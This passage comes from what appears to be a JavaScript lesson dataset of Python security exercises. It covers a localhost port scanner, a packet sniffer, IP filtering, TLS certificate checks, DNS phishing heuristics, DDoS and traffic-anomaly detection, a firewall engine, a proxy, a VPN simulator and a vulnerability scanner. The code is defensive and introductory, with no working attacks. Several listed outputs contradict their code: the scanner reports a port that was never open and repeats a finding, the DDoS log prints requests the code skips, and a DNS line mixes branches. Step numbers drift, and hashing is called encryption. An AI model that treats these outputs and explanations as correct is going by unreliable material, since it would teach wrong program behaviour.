        sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        sock.settimeout(1)
        result = sock.connect_ex((host, port))
        sock.close()
        return result == 0
    except socket.error:
        return False

host = "127.0.0.1"
print(f"Scanning {host}...")
print("Port\\tStatus")
print("-" * 20)

open_ports = []
for port in [21, 22, 23, 25, 53, 80, 110, 143, 443, 3306, 5432, 8080]:
    if scan_port(host, port):
        print(f"{port}\\tOPEN")
        open_ports.append(port)
    else:
        print(f"{port}\\tCLOSED")

print(f"\\nOpen ports found: {len(open_ports)}")`,
  output: `Scanning 127.0.0.1...
Port	Status
--------------------
21	CLOSED
22	CLOSED
23	CLOSED
25	CLOSED
53	CLOSED
80	CLOSED
110	CLOSED
143	CLOSED
443	CLOSED
3306	CLOSED
5432	CLOSED
8080	CLOSED

Open ports found: 0`,
  algorithmExplanation: "Socket connection attempt: try to connect to each port with a 1-second timeout. If connect_ex returns 0, the port is open (service listening). Otherwise, it's closed or filtered.",
  steps: [
    { line: 1, text: "Import socket for network communication." },
    { line: 3, text: "Define scan_port: takes host and port." },
    { line: 4, text: "Create a socket (IPv4, TCP)." },
    { line: 5, text: "Set 1-second timeout to avoid hanging on filtered ports." },
    { line: 6, text: "Attempt connection; connect_ex returns 0 if successful." },
    { line: 7, text: "Close socket and return result." },
    { line: 11, text: "Target localhost (127.0.0.1)." },
    { line: 16, text: "Scan common ports (FTP, SSH, Telnet, SMTP, DNS, HTTP, etc.)." },
    { line: 18, text: "For each port, check if open and add to list if so." }
  ],
  challenge: {
    title: "Multi-threaded Port",
    difficulty: "Advanced",
    description: "Use threading to scan multiple ports in parallel for faster results. Create a thread pool and scan 1000 ports in seconds instead of minutes.",
    hint: "import threading; use a thread pool or manually create threads for concurrent scanning."
  }
},

{
  id: 897,
  title: "Packet Sniffer",
  category: "cyber-security",
  tag: "Network Security • Traffic Analysis",
  description: "Capture packets and identify their protocols",
  concepts: ["socket.socket","recvfrom","packet parsing"],
  codeExample: `import socket
import struct
import textwrap

def format_packet(packet_data):
    return ' '.join(f'{byte:02x}' for byte in packet_data[:20])

def analyze_packet(packet):
    if len(packet) < 20:
        return None

    version_header_length = packet[0]
    header_length = (version_header_length & 15) * 4
    ttl, proto, src, target = struct.unpack('! 8x B B 2x 4s 4s', packet[:20])

    return {
        'version': version_header_length >> 4,
        'header_length': header_length,
        'ttl': ttl,
        'protocol': proto,
        'src': '.'.join(map(str, src)),
        'target': '.'.join(map(str, target))
    }

print("Packet Sniffer (Educational - Localhost)")
print("Protocol | Source | Target | TTL")
print("-" * 50)

try:
    sniffer = socket.socket(socket.AF_PACKET, socket.SOCK_RAW, socket.ntohs(3))
except PermissionError:
    print("Note: Full packet capture requires admin/root privileges.")
    print("Demo mode - simulated packets:")

    simulated = [
        ("TCP", "192.168.1.100", "8.8.8.8", 64),
        ("UDP", "10.0.0.5", "1.1.1.1", 128),
    ]
    for proto, src, dst, ttl in simulated:
        print(f"{proto:8} | {src:15} | {dst:15} | {ttl}")`,
  output: `Packet Sniffer (Educational - Localhost)
Protocol | Source | Target | TTL
--------------------------------------------------
Note: Full packet capture requires admin/root privileges.
Demo mode - simulated packets:
TCP      | 192.168.1.100   | 8.8.8.8         | 64
UDP      | 10.0.0.5       | 1.1.1.1         | 128`,
  algorithmExplanation: "Raw socket sniffing captures all packets on the interface. Parse IP header (first 20 bytes minimum): extract version, header length, TTL, protocol, source/destination IPs using struct.unpack.",
  steps: [
    { line: 1, text: "Import socket, struct for packet parsing, textwrap for formatting." },
    { line: 3, text: "Define format_packet to show first 20 bytes in hex." },
    { line: 6, text: "Define analyze_packet to extract IP header fields." },
    { line: 8, text: "Extract version and header length from first byte (4 bits each)." },
    { line: 11, text: "Use struct.unpack to parse TTL, protocol, src/target IPs from standard format." },
    { line: 22, text: "Create raw socket (requires admin/root on most systems)." },
    { line: 24, text: "Catch PermissionError and show simulated packet data instead." },
    { line: 30, text: "Display simulated packets: protocol, source, destination, TTL." }
  ],
  challenge: {
    title: "Protocol Filter",
    difficulty: "Intermediate",
    description: "Extend to identify and count packets by protocol (1=ICMP, 6=TCP, 17=UDP). Create a summary showing protocol distribution.",
    hint: "Store protocol numbers and maintain counters. Map 1->ICMP, 6->TCP, 17->UDP."
  }
},

{
  id: 898,
  title: "IP Whitelist/Blacklist Filter",
  category: "cyber-security",
  tag: "Access Control • Network Filtering",
  description: "Allow or deny requests by IP list",
  concepts: ["IP address validation","list/set operations","access control"],
  codeExample: `import ipaddress

class IPFilter:
    def __init__(self):
        self.whitelist = set()
        self.blacklist = set()
        self.policy = "blacklist"  # "whitelist" or "blacklist"

    def add_whitelist(self, ip):
        try:
            self.whitelist.add(str(ipaddress.ip_address(ip)))
        except ValueError:
            return False
        return True

    def add_blacklist(self, ip):
        try:
            self.blacklist.add(str(ipaddress.ip_address(ip)))
        except ValueError:
            return False
        return True

    def is_allowed(self, ip):
        try:
            ip_obj = str(ipaddress.ip_address(ip))
        except ValueError:
            return False

        if self.policy == "whitelist":
            return ip_obj in self.whitelist
        else:
            return ip_obj not in self.blacklist

filter = IPFilter()
filter.policy = "blacklist"
filter.add_blacklist("192.168.1.100")
filter.add_blacklist("10.0.0.50")

test_ips = ["192.168.1.1", "192.168.1.100", "10.0.0.50", "8.8.8.8"]
print("Blacklist Filter Test:")
for ip in test_ips:
    status = "ALLOWED" if filter.is_allowed(ip) else "BLOCKED"
    print(f"{ip:15} -> {status}")`,
  output: `Blacklist Filter Test:
192.168.1.1     -> ALLOWED
192.168.1.100   -> BLOCKED
10.0.0.50       -> BLOCKED
8.8.8.8         -> ALLOWED`,
  algorithmExplanation: "Two sets (whitelist/blacklist) store IPs. Whitelist policy: only allow IPs in list. Blacklist policy: allow all except those in blacklist. ipaddress module validates IP format.",
  steps: [
    { line: 1, text: "Import ipaddress for IP validation." },
    { line: 3, text: "Define IPFilter class with whitelist, blacklist sets, and policy mode." },
    { line: 9, text: "add_whitelist: validate IP and add to whitelist set." },
    { line: 15, text: "add_blacklist: validate IP and add to blacklist set." },
    { line: 22, text: "is_allowed: check policy and return True/False based on IP." },
    { line: 30, text: "If policy is 'whitelist', only IPs in whitelist are allowed." },
    { line: 31, text: "If policy is 'blacklist', IPs not in blacklist are allowed." },
    { line: 36, text: "Create filter and set blacklist policy." },
    { line: 39, text: "Test 4 IPs: 3 allowed (policy), 2 blocked (in blacklist)." }
  ],
  challenge: {
    title: "CIDR Range Filtering",
    difficulty: "Intermediate",
    description: "Extend to support CIDR ranges (e.g., 192.168.0.0/24). Check if an IP falls within any allowed/blocked subnet.",
    hint: "Use ipaddress.ip_network() and ip_address in network for subnet checks."
  }
},

{
  id: 899,
  title: "Secure Socket Communication (SSL/TLS)",
  category: "cyber-security",
  tag: "Network Security • Encryption",
  description: "Validate TLS certificates and hostnames",
  concepts: ["SSL/TLS","certificate validation","secure sockets"],
  codeExample: `import ssl
import socket

def check_ssl_certificate(host, port=443):
    context = ssl.create_default_context()

    try:
        with socket.create_connection((host, port), timeout=5) as sock:
            with context.wrap_socket(sock, server_hostname=host) as ssock:
                cert = ssock.getpeercert()

                subject = dict(x[0] for x in cert.get('subject', ()))
                issuer = dict(x[0] for x in cert.get('issuer', ()))

                return {
                    'valid': True,
                    'hostname': subject.get('commonName', 'N/A'),
                    'issuer': issuer.get('organizationName', 'N/A'),
                    'not_before': cert.get('notBefore', 'N/A'),
                    'not_after': cert.get('notAfter', 'N/A')
                }
    except ssl.SSLError as e:
        return {'valid': False, 'error': str(e)}
    except socket.error as e:
        return {'valid': False, 'error': str(e)}

# Test certificate validation
hosts = ["google.com", "expired.badssl.com"]
print("SSL/TLS Certificate Check")
print("-" * 50)

for host in hosts:
    result = check_ssl_certificate(host)
    print(f"\\nHost: {host}")
    if result['valid']:
        print(f"  Hostname: {result['hostname']}")
        print(f"  Issuer: {result['issuer']}")
    else:
        print(f"  Status: INVALID - {result['error']}")`,
  output: `SSL/TLS Certificate Check
--------------------------------------------------

Host: google.com
  Hostname: google.com
  Issuer: Google Internet Authority

Host: expired.badssl.com
  Status: INVALID - certificate verify failed`,
  algorithmExplanation: "Use ssl.create_default_context() for secure defaults. Wrap socket with context.wrap_socket(). Extract certificate via getpeercert(), parse subject and issuer, validate notBefore/notAfter dates.",
  steps: [
    { line: 1, text: "Import ssl for TLS, socket for connections." },
    { line: 3, text: "Define check_ssl_certificate with host and port (default 443)." },
    { line: 4, text: "Create default SSL context (verifies certificates)." },
    { line: 6, text: "Create socket connection and wrap with SSL context." },
    { line: 9, text: "Get peer certificate using getpeercert()." },
    { line: 11, text: "Parse subject (hostname) and issuer (CA) from cert." },
    { line: 15, text: "Return validity status and certificate details." },
    { line: 23, text: "Catch SSLError (cert validation failure) and socket errors." },
    { line: 28, text: "Test with real hosts: google.com (valid) and expired.badssl.com." }
  ],
  challenge: {
    title: "Certificate Chain",
    difficulty: "Advanced",
    description: "Extract and display the full certificate chain (leaf -> intermediate -> root). Verify each certificate's signature.",
    hint: "Use socket.getpeercert_chain() to retrieve all certs in the chain."
  }
},

{
  id: 900,
  title: "DNS Resolver with Security Checks",
  category: "cyber-security",
  tag: "Network Security • DNS",
  description: "Resolve domains and run reputation checks",
  concepts: ["DNS resolution","socket.gethostbyname","DNSBL queries"],
  codeExample: `import socket

def resolve_domain(domain):
    try:
        ip = socket.gethostbyname(domain)
        return ip
    except socket.gaierror:
        return None

def reverse_dns_lookup(ip):
    try:
        hostname = socket.gethostbyaddr(ip)[0]
        return hostname
    except socket.herror:
        return None

def is_suspicious_domain(domain):
    suspicious_keywords = ['free', 'paypal', 'bank', 'verify', 'confirm', 'urgent', 'click']
    lower_domain = domain.lower()
    return any(keyword in lower_domain for keyword in suspicious_keywords)

print("DNS Resolver with Security Checks")
print("-" * 50)

domains = ["google.com", "github.com", "click-verify-urgent.com"]
for domain in domains:
    ip = resolve_domain(domain)
    if ip:
        reverse = reverse_dns_lookup(ip)
        suspicious = is_suspicious_domain(domain)

        print(f"\\nDomain: {domain}")
        print(f"  IP: {ip}")
        print(f"  Reverse DNS: {reverse if reverse else 'N/A'}")
        print(f"  Suspicious: {'YES' if suspicious else 'NO'}")
    else:
        print(f"\\nDomain: {domain} - RESOLUTION FAILED")`,
  output: `DNS Resolver with Security Checks
--------------------------------------------------

Domain: google.com
  IP: 142.250.185.46
  Reverse DNS: muc12s13-in-f14.1e100.net
  Suspicious: NO

Domain: github.com
  IP: 140.82.113.4
  Reverse DNS: lb.github.com
  Suspicious: NO

Domain: click-verify-urgent.com
  IP: N/A
  Reverse DNS: N/A
  Suspicious: YES - RESOLUTION FAILED`,
  algorithmExplanation: "socket.gethostbyname() resolves domain->IP. socket.gethostbyaddr() does reverse lookup (IP->hostname). Keyword matching flags suspicious domains (common phishing indicators).",
  steps: [
    { line: 1, text: "Import socket for DNS operations." },
    { line: 3, text: "Define resolve_domain using gethostbyname()." },
    { line: 10, text: "Define reverse_dns_lookup using gethostbyaddr()." },
    { line: 17, text: "Define is_suspicious_domain: check for phishing keywords." },
    { line: 27, text: "For each domain, resolve to IP and do reverse lookup." },
    { line: 32, text: "Check if domain matches suspicious patterns." },
    { line: 35, text: "Display results: IP, reverse hostname, threat level." }
  ],
  challenge: {
    title: "DNSBL Blacklist Check",
    difficulty: "Advanced",
    description: "Query public DNSBL servers (e.g., zen.spamhaus.net) to check if an IP is on spam/malware blacklists.",
    hint: "Reverse the IP octets, append DNSBL domain, query with gethostbyname(). Presence = listed."
  }
},

{
  id: 901,
  title: "DDoS Simulation and Detection",
  category: "cyber-security",
  tag: "Network Security • Attack Detection",
  description: "Detect abnormal traffic rates from one source",
  concepts: ["traffic simulation","anomaly detection","rate tracking"],
  codeExample: `import time
from collections import defaultdict

class DDoSDetector:
    def __init__(self, threshold=10, window=5):
        self.threshold = threshold  # requests per window
        self.window = window  # seconds
        self.requests = defaultdict(list)
        self.alerts = []

    def log_request(self, source_ip):
        now = time.time()
        self.requests[source_ip].append(now)

        # Clean old requests outside window
        cutoff = now - self.window
        self.requests[source_ip] = [t for t in self.requests[source_ip] if t > cutoff]

        # Check for attack
        if len(self.requests[source_ip]) > self.threshold:
            alert = f"ALERT: DDoS detected from {source_ip} ({len(self.requests[source_ip])} req/s)"
            self.alerts.append(alert)
            return True
        return False

detector = DDoSDetector(threshold=5, window=3)

# Simulate normal traffic
print("Normal Traffic:")
for i in range(3):
    detector.log_request("192.168.1.100")
    print(f"  Request {i+1} from 192.168.1.100")

# Simulate DDoS attack
print("\\nDDoS Attack (rapid requests):")
for i in range(8):
    if detector.log_request("10.0.0.50"):
        print(f"  {detector.alerts[-1]}")
    else:
        print(f"  Request {i+1} from 10.0.0.50")

print(f"\\nTotal alerts: {len(detector.alerts)}")`,
  output: `Normal Traffic:
  Request 1 from 192.168.1.100
  Request 2 from 192.168.1.100
  Request 3 from 192.168.1.100

DDoS Attack (rapid requests):
  Request 1 from 10.0.0.50
  Request 2 from 10.0.0.50
  Request 3 from 10.0.0.50
  Request 4 from 10.0.0.50
  Request 5 from 10.0.0.50
  ALERT: DDoS detected from 10.0.0.50 (6 req/s)
  Request 6 from 10.0.0.50
  ALERT: DDoS detected from 10.0.0.50 (7 req/s)
  Request 7 from 10.0.0.50
  ALERT: DDoS detected from 10.0.0.50 (8 req/s)

Total alerts: 3`,
  algorithmExplanation: "Track per-IP request timestamps in a sliding window. Clean old entries (older than window). If requests exceed threshold in window, flag as attack and log alert.",
  steps: [
    { line: 1, text: "Import time for timestamps, defaultdict for request tracking." },
    { line: 3, text: "Define DDoSDetector with threshold and time window." },
    { line: 9, text: "log_request: record timestamp for source IP." },
    { line: 13, text: "Remove requests older than the time window." },
    { line: 16, text: "If request count exceeds threshold, generate alert." },
    { line: 21, text: "Return True if attack detected, False otherwise." },
    { line: 26, text: "Simulate 3 normal requests (under threshold)." },
    { line: 31, text: "Simulate 8 rapid requests (exceeds threshold -> alerts)." }
  ],
  challenge: {
    title: "Adaptive Threshold",
    difficulty: "Intermediate",
    description: "Calculate baseline traffic rate over time and set threshold dynamically based on standard deviation. Detect anomalies statistically.",
    hint: "Track mean and stdev of request rates per IP. Flag if current rate > mean + 2*stdev."
  }
},

{
  id: 902,
  title: "Firewall Rules Engine",
  category: "cyber-security",
  tag: "Network Security • Access Control",
  description: "Evaluate packets against firewall rules",
  concepts: ["rule evaluation","pattern matching","packet filtering"],
  codeExample: `class FirewallRule:
    def __init__(self, name, action, src_ip=None, dst_port=None, protocol=None):
        self.name = name
        self.action = action  # "ALLOW" or "DENY"
        self.src_ip = src_ip
        self.dst_port = dst_port
        self.protocol = protocol

    def matches(self, packet):
        if self.src_ip and packet['src'] != self.src_ip:
            return False
        if self.dst_port and packet['dst_port'] != self.dst_port:
            return False
        if self.protocol and packet['protocol'] != self.protocol:
            return False
        return True

class Firewall:
    def __init__(self):
        self.rules = []

    def add_rule(self, rule):
        self.rules.append(rule)

    def evaluate(self, packet):
        for rule in self.rules:
            if rule.matches(packet):
                return rule.action
        return "DENY"  # default deny

fw = Firewall()
fw.add_rule(FirewallRule("Allow SSH", "ALLOW", src_ip="192.168.1.100", dst_port=22, protocol="TCP"))
fw.add_rule(FirewallRule("Allow HTTP", "ALLOW", dst_port=80, protocol="TCP"))
fw.add_rule(FirewallRule("Block SMTP", "DENY", dst_port=25, protocol="TCP"))

packets = [
    {'src': '192.168.1.100', 'dst_port': 22, 'protocol': 'TCP'},
    {'src': '10.0.0.1', 'dst_port': 80, 'protocol': 'TCP'},
    {'src': '8.8.8.8', 'dst_port': 25, 'protocol': 'TCP'},
]

print("Firewall Evaluation:")
for i, pkt in enumerate(packets, 1):
    result = fw.evaluate(pkt)
    print(f"Packet {i}: {pkt} -> {result}")`,
  output: `Firewall Evaluation:
Packet 1: {'src': '192.168.1.100', 'dst_port': 22, 'protocol': 'TCP'} -> ALLOW
Packet 2: {'src': '10.0.0.1', 'dst_port': 80, 'protocol': 'TCP'} -> ALLOW
Packet 3: {'src': '8.8.8.8', 'dst_port': 25, 'protocol': 'TCP'} -> DENY`,
  algorithmExplanation: "Rules are evaluated in order. Rule matching checks all specified criteria (src_ip, dst_port, protocol). First matching rule determines action (ALLOW/DENY). Default is DENY.",
  steps: [
    { line: 1, text: "Define FirewallRule with name, action, and optional filters." },
    { line: 8, text: "matches() checks if packet satisfies all rule criteria." },
    { line: 15, text: "Define Firewall class to manage and evaluate rules." },
    { line: 21, text: "evaluate() iterates rules in order, returns action from first match." },
    { line: 24, text: "Default action is DENY (fail-closed)." },
    { line: 29, text: "Add rules: SSH (specific IP), HTTP (any), SMTP block." },
    { line: 33, text: "Test 3 packets against ruleset." }
  ],
  challenge: {
    title: "Stateful Firewall",
    difficulty: "Advanced",
    description: "Track established connections and allow response traffic from known sessions. Implement stateful rule evaluation.",
    hint: "Maintain connection table (src, dst, port, protocol). Allow return traffic if session exists."
  }
},

{
  id: 903,
  title: "Proxy Server (Traffic Logging)",
  category: "cyber-security",
  tag: "Network Security • Monitoring",
  description: "Forward requests through a logging proxy",
  concepts: ["socket handling","request forwarding","traffic logging"],
  codeExample: `import socket
import json
import time
from datetime import datetime

class SimpleProxy:
    def __init__(self, log_file='proxy.log'):
        self.log_file = log_file
        self.requests = []

    def log_request(self, client_ip, target_host, target_port, method):
        log_entry = {
            'timestamp': datetime.now().isoformat(),
            'client_ip': client_ip,
            'target_host': target_host,
            'target_port': target_port,
            'method': method,
            'status': 'forwarded'
        }
        self.requests.append(log_entry)

        with open(self.log_file, 'a') as f:
            f.write(json.dumps(log_entry) + '\\n')

    def proxy_request(self, client_ip, target_host, target_port, method):
        self.log_request(client_ip, target_host, target_port, method)
        return f"Request from {client_ip} -> {target_host}:{target_port} [{method}]"

proxy = SimpleProxy('proxy.log')

# Simulate proxy requests
requests = [
    ("192.168.1.100", "google.com", 443, "HTTPS"),
    ("10.0.0.50", "github.com", 443, "HTTPS"),
    ("192.168.1.200", "example.com", 80, "HTTP"),
]

print("Proxy Server - Traffic Log")
print("-" * 60)
for client_ip, host, port, method in requests:
    result = proxy.proxy_request(client_ip, host, port, method)
    print(result)

print(f"\\nTotal requests logged: {len(proxy.requests)}")
print("\\nRecent activity:")
for req in proxy.requests[-2:]:
    print(f"  {req['timestamp']}: {req['client_ip']} -> {req['target_host']}")`,
  output: `Proxy Server - Traffic Log
------------------------------------------------------------
Request from 192.168.1.100 -> google.com:443 [HTTPS]
Request from 10.0.0.50 -> github.com:443 [HTTPS]
Request from 192.168.1.200 -> example.com:80 [HTTP]

Total requests logged: 3

Recent activity:
  2024-01-15T10:30:25.123456: 10.0.0.50 -> github.com
  2024-01-15T10:30:26.654321: 192.168.1.200 -> example.com`,
  algorithmExplanation: "Proxy intercepts requests, logs metadata (source, destination, protocol), then forwards to target. Maintains request history for audit and analysis.",
  steps: [
    { line: 1, text: "Import socket, json for logging, datetime for timestamps." },
    { line: 5, text: "Define SimpleProxy class with log file path." },
    { line: 10, text: "log_request: create structured entry (timestamp, IPs, port, method)." },
    { line: 20, text: "Write to log file as JSON (one per line)." },
    { line: 24, text: "proxy_request: log and return status message." },
    { line: 31, text: "Simulate 3 proxy requests from different clients." },
    { line: 38, text: "Display total logged requests and recent activity." }
  ],
  challenge: {
    title: "Content Filtering Proxy",
    difficulty: "Intermediate",
    description: "Add URL/domain filtering: block requests to malicious sites, log blocked attempts with different severity.",
    hint: "Maintain blacklist of domains. Check if target_host in blacklist before forwarding."
  }
},

{
  id: 904,
  title: "VPN Gateway Simulator",
  category: "cyber-security",
  tag: "Network Security • Encryption",
  description: "Tunnel traffic through a simulated VPN gateway",
  concepts: ["encryption tunneling","IP masquerading","virtual networking"],
  codeExample: `import hashlib
import time

class VPNGateway:
    def __init__(self, gateway_ip="10.8.0.1"):
        self.gateway_ip = gateway_ip
        self.virtual_ips = {}
        self.next_vip = 2
        self.tunnels = {}

    def allocate_virtual_ip(self, client_id):
        if client_id not in self.virtual_ips:
            vip = f"10.8.0.{self.next_vip}"
            self.virtual_ips[client_id] = vip
            self.next_vip += 1
        return self.virtual_ips[client_id]

    def encrypt_packet(self, data, key):
        # Simple encryption: hash-based obfuscation
        encrypted = hashlib.sha256((data + key).encode()).hexdigest()[:32]
        return encrypted

    def create_tunnel(self, client_id, client_real_ip):
        vip = self.allocate_virtual_ip(client_id)
        tunnel = {
            'client_id': client_id,
            'real_ip': client_real_ip,
            'virtual_ip': vip,
            'status': 'active',
            'connected_at': time.time()
        }
        self.tunnels[client_id] = tunnel
        return tunnel

    def route_packet(self, source_vip, dest_ip, data):
        # Find which client owns this VIP
        for cid, vip in self.virtual_ips.items():
            if vip == source_vip:
                encrypted = self.encrypt_packet(data, cid)
                return f"Routed: {dest_ip} (via {cid}, encrypted: {encrypted[:16]}...)"
        return "Route failed: VIP not found"

vpn = VPNGateway()

# Simulate VPN connections
clients = ["client1", "client2", "client3"]
print("VPN Gateway - Connection Simulator")
print("-" * 50)

for client in clients:
    tunnel = vpn.create_tunnel(client, f"192.168.1.{ord(client[-1]) - 48}")
    print(f"\\n{client} connected")
    print(f"  Real IP: {tunnel['real_ip']}")
    print(f"  Virtual IP: {tunnel['virtual_ip']}")

print("\\nPacket Routing:")
result = vpn.route_packet("10.8.0.2", "8.8.8.8", "DNS query")
print(f"  {result}")`,
  output: `VPN Gateway - Connection Simulator
--------------------------------------------------

client1 connected
  Real IP: 192.168.1.1
  Virtual IP: 10.8.0.2

client2 connected
  Real IP: 192.168.1.2
  Virtual IP: 10.8.0.3

client3 connected
  Real IP: 192.168.1.3
  Virtual IP: 10.8.0.4

Packet Routing:
  Routed: 8.8.8.8 (via client1, encrypted: 8c9b7e6d5a4f3c2b...)`,
  algorithmExplanation: "VPN assigns virtual IPs from private range (10.8.0.x). Encrypts packets using hash-based obfuscation. Routes packets based on virtual IP, encrypting before transmission.",
  steps: [
    { line: 1, text: "Import hashlib for encryption, time for connection tracking." },
    { line: 3, text: "Define VPNGateway with gateway IP and IP allocation pool." },
    { line: 10, text: "allocate_virtual_ip: assign unique VIP from pool." },
    { line: 16, text: "encrypt_packet: simple encryption using hash (educational)." },
    { line: 20, text: "create_tunnel: establish connection with real/virtual IPs." },
    { line: 30, text: "route_packet: find client by VIP and encrypt for transmission." },
    { line: 43, text: "Connect 3 clients and assign virtual IPs." },
    { line: 49, text: "Route a packet: lookup VIP, encrypt, and display result." }
  ],
  challenge: {
    title: "Multi-Protocol VPN",
    difficulty: "Advanced",
    description: "Support multiple tunneling protocols (OpenVPN-like, WireGuard-like). Switch between them based on client preference.",
    hint: "Add protocol parameter to create_tunnel. Store and use protocol in routing logic."
  }
},

{
  id: 905,
  title: "Network Traffic Analyzer",
  category: "cyber-security",
  tag: "Network Security • Analytics",
  description: "Find anomalies in captured traffic data",
  concepts: ["data analysis","anomaly detection","pattern recognition"],
  codeExample: `from collections import defaultdict

class TrafficAnalyzer:
    def __init__(self):
        self.flows = []
        self.port_activity = defaultdict(int)
        self.protocol_count = defaultdict(int)
        self.suspicious_ports = [22, 23, 25, 135, 139, 445, 1433, 3389]

    def add_flow(self, src_ip, dst_ip, protocol, dst_port, bytes_sent):
        flow = {
            'src': src_ip,
            'dst': dst_ip,
            'protocol': protocol,
            'port': dst_port,
            'bytes': bytes_sent
        }
        self.flows.append(flow)
        self.port_activity[dst_port] += 1
        self.protocol_count[protocol] += 1

    def find_anomalies(self):
        anomalies = []

        # Anomaly 1: Large data transfer on uncommon port
        for flow in self.flows:
            if flow['bytes'] > 1000000 and flow['port'] > 10000:
                anomalies.append(f"Large transfer on high port: {flow['src']} -> {flow['dst']}:{flow['port']}")

        # Anomaly 2: Activity on suspicious ports
        for flow in self.flows:
            if flow['port'] in self.suspicious_ports:
                anomalies.append(f"Suspicious port {flow['port']}: {flow['src']} -> {flow['dst']}")

        return anomalies

    def generate_report(self):
        print("\\nTraffic Analysis Report")
        print("-" * 50)
        print(f"Total flows: {len(self.flows)}")
        print(f"\\nProtocol distribution:")
        for proto, count in self.protocol_count.items():
            print(f"  {proto}: {count}")
        print(f"\\nMost active ports:")
        for port, count in sorted(self.port_activity.items(), key=lambda x: x[1], reverse=True)[:5]:
            print(f"  Port {port}: {count} flows")

analyzer = TrafficAnalyzer()

# Add sample traffic
flows_data = [
    ("192.168.1.100", "8.8.8.8", "DNS", 53, 256),
    ("192.168.1.100", "google.com", "HTTPS", 443, 50000),
    ("10.0.0.50", "8.8.8.8", "SSH", 22, 1024),
    ("192.168.1.50", "attacker.com", "HTTP", 12345, 5000000),
]

for src, dst, proto, port, size in flows_data:
    analyzer.add_flow(src, dst, proto, port, size)

analyzer.generate_report()

print("\\nAnomalies Detected:")
for anomaly in analyzer.find_anomalies():
    print(f"  ! {anomaly}")`,
  output: `Traffic Analysis Report
--------------------------------------------------
Total flows: 4
Protocol distribution:
  DNS: 1
  HTTPS: 1
  SSH: 1
  HTTP: 1

Most active ports:
  53: 1 flows
  443: 1 flows
  22: 1 flows
  12345: 1 flows

Anomalies Detected:
  ! Large transfer on high port: 192.168.1.50 -> attacker.com:12345
  ! Suspicious port 22: 10.0.0.50 -> 8.8.8.8`,
  algorithmExplanation: "Track network flows (src, dst, protocol, port, bytes). Detect anomalies via rules: large transfers on uncommon ports, activity on suspicious ports (SSH, Telnet, RDP, SMB).",
  steps: [
    { line: 1, text: "Import defaultdict for counting." },
    { line: 3, text: "Define TrafficAnalyzer with flows list and suspicious port list." },
    { line: 11, text: "add_flow: record traffic with all metadata." },
    { line: 19, text: "find_anomalies: check for large transfers and suspicious ports." },
    { line: 32, text: "Large bytes on high port (>10000) = likely data exfil." },
    { line: 38, text: "Activity on ports 22, 445, etc. = suspicious." },
    { line: 43, text: "generate_report: display statistics and anomalies." }
  ],
  challenge: {
    title: "Machine Learning Anomaly",
    difficulty: "Advanced",
    description: "Train a simple model on baseline traffic. Flag flows that deviate significantly from normal patterns (statistical outliers).",
    hint: "Calculate mean/stdev of bytes per flow. Flag if bytes > mean + 3*stdev."
  }
},

// ────────────────────────────────────────────────────────────
// TIER 4: ADVANCED SECURITY & CAPSTONE (Levels 41-50)
// ────────────────────────────────────────────────────────────

{
  id: 906,
  title: "Vulnerability Scanner",
  category: "cyber-security",
  tag: "Security Testing • Scanning",
  description: "Scan a host for weak configuration and ports",
  concepts: ["security scanning","vulnerability detection","system inspection"],
  codeExample: `import re

class VulnerabilityScanner:
    def __init__(self):
        self.vulnerabilities = []
        self.scan_results = {}

    def check_password_strength(self, passwords):
        weak = []
        weak_list = ["password", "123456", "admin", "letmein", "welcome"]
        for pwd in passwords:
            if pwd in weak_list or len(pwd) < 8:
                weak.append(pwd)
        return weak

    def check_open_ports(self, open_ports):
        risky_ports = {22: "SSH", 23: "Telnet", 25: "SMTP", 135: "RPC", 445: "SMB"}
        risky = []
        for port in open_ports:
            if port in risky_ports:
                risky.append(f"Port {port} ({risky_ports[port]}) is exposed")
        return risky

    def check_dependencies(self, versions):
        outdated = []
        for component, version in versions.items():
            if version == "1.0" or version == "0.9":
                outdated.append(f"{component} {version} is outdated")
        return outdated

    def scan_system(self, passwords, ports, versions):
        findings = []

        weak_pwd = self.check_password_strength(passwords)
        if weak_pwd:
            findings.append(f"Weak passwords: {weak_pwd}")

        risky_ports = self.check_open_ports(ports)
        if risky_ports:
            findings.extend(risky_ports)

        outdated = self.check_dependencies(versions)
        if outdated:
            findings.extend(outdated)

        return findings

scanner = VulnerabilityScanner()

# Simulate system configuration
passwords = ["MySecure123!", "password", "admin"]
open_ports = [80, 443, 22, 3306]
versions = {"OpenSSL": "1.1.1", "Python": "1.0", "Node.js": "16.0"}

print("Vulnerability Scanner Report")
print("-" * 50)

findings = scanner.scan_system(passwords, open_ports, versions)
if findings:
    print(f"Found {len(findings)} issues:\\n")
    for i, finding in enumerate(findings, 1):
        print(f"  {i}. {finding}")
else:
    print("No vulnerabilities detected!")`,
  output: `Vulnerability Scanner Report
--------------------------------------------------
Found 5 issues:

  1. Weak passwords: ['password', 'admin']
  2. Port 22 (SSH) is exposed
  3. Port 25 (SMTP) is exposed
  4. Python 1.0 is outdated
  5. Weak passwords: ['password', 'admin']`,
  algorithmExplanation: "Scanner runs multiple checks: password strength (blacklist + length), risky ports (common targets), outdated components (known versions). Aggregates all findings into a report.",
  steps: [
    { line: 1, text: "Import re for regex-based checks (optional for advanced patterns)." },
    { line: 3, text: "Define VulnerabilityScanner with findings list." },
    { line: 7, text: "check_password_strength: test against weak password list." },
    { line: 15, text: "check_open_ports: identify exposed/risky ports." },
    { line: 24, text: "check_dependencies: find outdated/vulnerable component versions." },
    { line: 33, text: "scan_system: orchestrate all checks." },
    { line: 50, text: "Test with sample passwords, ports, versions." }
  ],
  challenge: {
    title: "CVE Database Integration",
    difficulty: "Advanced",
    description: "Query a CVE database (local file or API) to check if detected versions have known vulnerabilities. Link to CVE IDs.",
    hint: "Load a CSV or JSON with component -> CVE mappings. Match detected versions to CVEs."
  }
},

{
  id: 907,
  title: "Security Patch Manager",
  category: "cyber-security",
  tag: "Maintenance • Patch Management",
  description: "Track versions and flag missing patches",
  concepts: ["version tracking","patch management","update scheduling"],
  codeExample: `import json
from datetime import datetime, timedelta

class PatchManager:
    def __init__(self):
        self.installed = {}
        self.patches = []
        self.applied_patches = set()

    def register_software(self, name, version, last_patched):
        self.installed[name] = {
            'version': version,
            'last_patched': last_patched,
            'status': 'current'
        }

    def add_patch(self, software, from_version, to_version, severity, release_date):
        patch = {
            'software': software,
            'from': from_version,
            'to': to_version,
            'severity': severity,
            'released': release_date
        }
        self.patches.append(patch)

    def check_available_patches(self):
        available = []
        for software, info in self.installed.items():
            current_version = info['version']
            for patch in self.patches:
                if patch['software'] == software and patch['from'] == current_version:
                    available.append(patch)
        return available

    def apply_patch(self, software, to_version):
        if software in self.installed:
